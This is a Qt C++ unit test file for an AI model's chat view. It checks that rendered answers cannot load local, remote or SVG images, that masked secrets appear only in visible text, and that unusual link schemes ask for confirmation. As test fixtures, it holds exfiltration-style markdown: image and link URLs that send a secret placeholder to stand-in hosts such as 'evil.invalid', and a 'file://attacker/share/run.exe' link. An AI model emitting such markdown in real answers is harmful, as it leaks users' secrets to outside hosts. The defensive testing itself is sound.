#include "ChatView.h"

#include <QDir>
#include <QImage>
#include <QTemporaryDir>
#include <QTextBlock>
#include <QTextDocument>
#include <QtTest>

using namespace assistant;

// A view that records which pictures the document asked for.
class RecordingView : public ChatView
{
public:
    QStringList asked;
    QStringList loaded;

protected:
    QVariant loadResource(int type, const QUrl &name) override
    {
        const QVariant value = ChatView::loadResource(type, name);
        asked << name.toString();
        if (value.isValid())
            loaded << name.toString();
        return value;
    }
};

class ChatViewTest : public QObject
{
    Q_OBJECT

private slots:
    void picturesOnlyFromTheAnswerItself()
    {
        // An answer can come from an attacker's text: no file, no other computer, no SVG.
        QTemporaryDir dir;
        const QString local = QDir(dir.path()).filePath("local.png");
        QImage red(4, 4, QImage::Format_RGB32);
        red.fill(Qt::red);
        QVERIFY(red.save(local));
        QByteArray png;
        {
            QBuffer buffer(&png);
            buffer.open(QIODevice::WriteOnly);
            red.save(&buffer, "PNG");
        }
        RecordingView view;
        view.resize(400, 300);
        SecretMask secrets;
        view.showMarkdown("![a](" + local + ")\n\n![b](//attacker/share/x.png)\n\n![c](http://attacker.invalid/x.png)\n\n"
                              "![d](data:image/svg+xml;base64," + QString::fromLatin1(QByteArray("<svg/>").toBase64()) + ")\n\n"
                              "![e](data:image/png;base64," + QString::fromLatin1(png.toBase64()) + ")\n",
                          secrets);
        view.show();
        QVERIFY(QTest::qWaitForWindowExposed(&view));
        QVERIFY2(view.asked.size() >= 4, qPrintable(view.asked.join('\n')));
        QVERIFY2(view.loaded.size() == 1, qPrintable(view.asked.join(QLatin1Char('\n')).left(600)));
        QVERIFY(view.loaded.first().startsWith("data:image/png"));
    }

    void secretsOnlyInTheVisibleText()
    {
        SecretMask secrets;
        const QString masked = secrets.mask("password=Sup3rS3cretValue!");
        QVERIFY2(masked.contains("«SECRET_1»"), qPrintable(masked));
        ChatView view;
        view.showMarkdown("Value: «SECRET_1»\n\n[link](http://evil.invalid/?k=«SECRET_1»)\n\n"
                          "![p](//evil/«SECRET_1».png)\n",
                          secrets);
        const QString text = view.document()->toPlainText();
        QVERIFY2(text.contains("Value: Sup3rS3cretValue!"), qPrintable(text));
        // The link's and the picture's addresses keep the placeholder.
        const QString html = view.document()->toHtml();
        QVERIFY2(!html.contains("evil.invalid/?k=Sup3r") && !html.contains("evil/Sup3r"), qPrintable(html));
        QVERIFY(html.contains("evil.invalid/?k=%C2%ABSECRET_1%C2%BB") || html.contains("evil.invalid/?k=«SECRET_1»"));
    }

    void unusualLinksAsk()
    {
        ChatView view;
        QList<QUrl> opened, asked;
        bool agree = false;
        view.setOpener([&](const QUrl &url) { opened << url; });
        view.setAsker([&](const QUrl &url) {
            asked << url;
            return agree;
        });
        view.openLink(QUrl("https://example.com/"));
        view.openLink(QUrl("mailto:a@example.com"));
        QCOMPARE(opened.size(), 2);
        QVERIFY(asked.isEmpty());
        view.openLink(QUrl("file://attacker/share/run.exe"));
        view.openLink(QUrl("ms-settings:"));
        QCOMPARE(asked.size(), 2);
        QCOMPARE(opened.size(), 2);
        agree = true;
        view.openLink(QUrl("ms-settings:"));
        QCOMPARE(opened.size(), 3);
    }
};

QTEST_MAIN(ChatViewTest)
#include "tst_chatview.moc"
